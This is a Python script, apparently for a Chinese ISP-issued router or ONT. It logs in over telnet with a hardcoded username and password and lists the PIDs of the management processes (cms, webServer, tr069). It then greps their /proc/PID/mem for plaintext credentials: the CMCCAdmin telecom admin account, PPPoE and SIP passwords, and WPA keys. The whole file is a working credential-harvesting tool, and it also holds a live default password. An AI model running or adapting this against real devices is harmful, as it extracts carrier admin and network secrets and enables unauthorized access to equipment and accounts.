#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""最简版：直接 grep -a 扫 cms/webServer 的 /proc/PID/mem 拿明文密码"""
import sys
import time
import warnings

with warnings.catch_warnings():
    warnings.simplefilter("ignore", category=DeprecationWarning)
    import telnetlib

HOST = "192.168.1.1"
USR = "user"
PSW = "gdgw9%hb"
TIMEOUT = 15


def read_until(tn, patterns, timeout=TIMEOUT):
    encs = []
    for p in patterns:
        for e in ("ascii", "gbk", "utf-8", "latin1"):
            try:
                encs.append((p.encode(e), e))
            except Exception:
                pass
    encoded = [p for p, _ in encs]
    idx, _, data = tn.expect(encoded, timeout=timeout)
    if idx >= 0:
        _, enc = encs[idx]
        try:
            return data.decode(enc, errors="ignore"), enc
        except Exception:
            return data.decode("latin1", errors="ignore"), "latin1"
    return data.decode("latin1", errors="ignore"), "latin1"


def sh(tn, cmd, timeout=600, enc="ascii"):
    tn.write((cmd + "\n").encode("ascii"))
    out_parts = []
    deadline = time.time() + timeout
    last_read = time.time()
    while time.time() < deadline:
        try:
            chunk = tn.read_until(b"XxX_No_PrOmPt_XxX", timeout=1.0)
            if chunk:
                out_parts.append(chunk.decode(enc, errors="ignore"))
                last_read = time.time()
        except Exception:
            pass
        all_out = "".join(out_parts)
        lines = all_out.rstrip().splitlines()
        if lines:
            last = lines[-1].strip()
            if 0 < len(last) < 140 and ("-ash:" not in last) and \
               (last.rstrip().endswith("$") or last.rstrip().endswith("#") or last.rstrip().endswith(">")) \
               and time.time() - last_read > 0.6:
                break
        if time.time() - last_read > 60:
            break
        time.sleep(0.05)
    return "".join(out_parts)


def strip_echo(output, cmd):
    lines = output.splitlines()
    i = 0
    while i < len(lines) and lines[i].strip() != cmd.strip():
        i += 1
    if i < len(lines):
        lines = lines[i+1:]
    if lines:
        last = lines[-1].strip()
        if len(last) < 140 and (last.endswith("$") or last.endswith("#") or last.endswith(">")):
            lines = lines[:-1]
    return "\n".join(lines)


def main():
    tn = telnetlib.Telnet(HOST, 23, timeout=TIMEOUT)
    read_until(tn, ["login:", "Login:"])
    tn.write((USR + "\n").encode("ascii"))
    read_until(tn, ["Password:", "password:"])
    tn.write((PSW + "\n").encode("ascii"))
    read_until(tn, ["$", "#", ">"])
    print("[+] Login OK\n")

    # 确认 PID
    print("=== Step 1: 确认识别关键进程 PID ===")
    out = sh(tn,
            "for p in $(ls /proc); do case $p in ''|*[!0-9]*) continue;; esac; c=$(cat /proc/$p/cmdline 2>/dev/null); case \"$c\" in *cms*|*webServer*|*appm*|*tr069*|*um_*|*xgpon*) echo \"PID=$p CMD=$c\";; esac; done",
            timeout=40)
    cleaned = strip_echo(out,
            "for p in $(ls /proc); do case $p in ''|*[!0-9]*) continue;; esac; c=$(cat /proc/$p/cmdline 2>/dev/null); case \"$c\" in *cms*|*webServer*|*appm*|*tr069*|*um_*|*xgpon*) echo \"PID=$p CMD=$c\";; esac; done")
    print(cleaned)

    # 主菜：对 PID=1809(cms), 1894(webServer), 以及所有 /proc/*/mem 用 grep 扫
    # grep -a (把二进制当文本) -s (no msg) -i (忽略大小写) -n (行号，其实这里是偏移块编号)
    # -B1 -A10 (前后上下文) --text (同 -a) -m 100 (每个文件最多100匹配)
    KEYWORDS = r"CMCCAdmin|aucTeleAccount|aucTele|UserPassword|TeleAccount|AdminPass|_Pass|PassWord|SIP.*Password|PPPoE.*Pass|WPA.*Key|PreSharedKey|Passphrase|password=\"|username=\"admin\""
    # 注：grep 只看 /proc/PID/mem（不读 environ/cmdline 避免重复命中）。先试 PID 1809 + 1894 再所有。
    for desc, cmd in [
        ("PID 1809 cms 进程内存 (grep -B2 -A12)",
         f"grep -a -s -i -n -B2 -A12 -m 80 -E '{KEYWORDS}' /proc/1809/mem"),
        ("PID 1894 webServer 进程内存",
         f"grep -a -s -i -n -B2 -A12 -m 80 -E '{KEYWORDS}' /proc/1894/mem"),
        ("全部 /proc/*/mem 通配搜索 (限前 120 条)",
         f"grep -a -s -i -n -B2 -A8 -m 120 -E '{KEYWORDS}' /proc/[0-9]*/mem"),
        ("搜索 XML 结构字符串 'Value Name=' + 'aucTele' 组合 (前 40 条)",
         f"grep -a -s -n -B1 -A5 -m 40 -E 'Value Name=|aucTeleAccountName|aucTeleAccountPassword|CMCCAdmin' /proc/1809/mem /proc/1894/mem"),
    ]:
        print(f"\n=== Step: {desc} ===")
        print(f"    cmd = {cmd[:140]}...")
        t0 = time.time()
        out = sh(tn, cmd, timeout=420)
        print(f"    耗时 {time.time()-t0:.1f}s")
        cleaned = strip_echo(out, cmd)
        # 过滤
        filtered = [l for l in cleaned.splitlines()
                    if l and "Permission denied" not in l
                    and "No such file" not in l
                    and "Bad address" not in l
                    and "Operation not permitted" not in l
                    and "Input/output" not in l
                    and "Is a directory" not in l]
        if filtered:
            print(f"    命中 {len(filtered)} 行:")
            for l in filtered[:200]:
                print("   >>>", l)
        else:
            print("    (无命中；或输出中只有权限错误)")
            if len(cleaned) < 500:
                print("    原始输出:\n" + cleaned[:500])

    tn.close()
    print("\n[*] DONE")


if __name__ == "__main__":
    main()
